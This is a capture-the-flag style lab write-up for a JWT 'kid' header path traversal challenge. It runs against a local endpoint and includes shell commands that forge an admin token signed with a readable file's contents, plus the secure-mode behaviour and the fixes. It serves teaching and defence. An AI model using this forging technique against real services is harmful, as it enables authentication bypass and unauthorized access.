# Challenge 03: kid header path traversal

- Category: JWT
- Vulnerable endpoint: `POST /challenges/kid-path-traversal/vault`
- Difficulty: intermediate

## What is wrong

The verifier resolves the `kid` header against the key directory with no
sanitization, so `../` segments escape the directory and any readable file
on disk becomes a candidate signing key. The lab publishes a team notes
file over HTTP; its contents are all the attacker needs.

## Attack walkthrough (local lab only)

Start the lab:

```bash
uvicorn app:app --port 8000
```

Read the public note file whose contents the attacker knows:

```bash
NOTE=$(curl -s http://127.0.0.1:8000/challenges/kid-path-traversal/notes)
echo "$NOTE"
```

Forge a token signed with those bytes while pointing `kid` at the same file
through a traversal path:

```bash
FORGED=$(python3 scripts/forge_token.py --secret "$NOTE" \
  --header '{"alg":"HS256","typ":"JWT","kid":"../notes/public_notes.txt"}' \
  --claim sub=admin --claim role=admin --exp-offset 600)
curl -s -X POST http://127.0.0.1:8000/challenges/kid-path-traversal/vault \
  -H "Authorization: Bearer $FORGED"
```

Expected result (vulnerable mode): HTTP 200. The server joined `keys/` with
`../notes/public_notes.txt`, read the file, and verified the signature
against attacker-chosen key material.

## Secure mode

Restart with `PIAP_SECURE_MODE=1` and repeat. The endpoint returns HTTP 401
because `kid` must match a strict identifier format and must be one of the
registered key ids. The walkthrough also confirms the honest path still
works: `GET /challenges/kid-path-traversal/token?user=admin` followed by the
vault returns HTTP 200 in both modes.

## Fix

- Treat `kid` as an untrusted identifier, never a path.
- Validate it against a strict format allowlist and resolve it through a
  registered key table only.
- Reject any value containing separators, dots, or unusual characters.

## Code pointers

- Vulnerable resolution: `app/store.py` (`LabState.kid_key_bytes`).
- Both branches: `app/challenges/kid_path_traversal.py` (`vault`).

## References

- PortSwigger Web Security Academy: JWT attacks (kid header injection).
- RFC 7515, section 4.1.4 (kid header semantics).
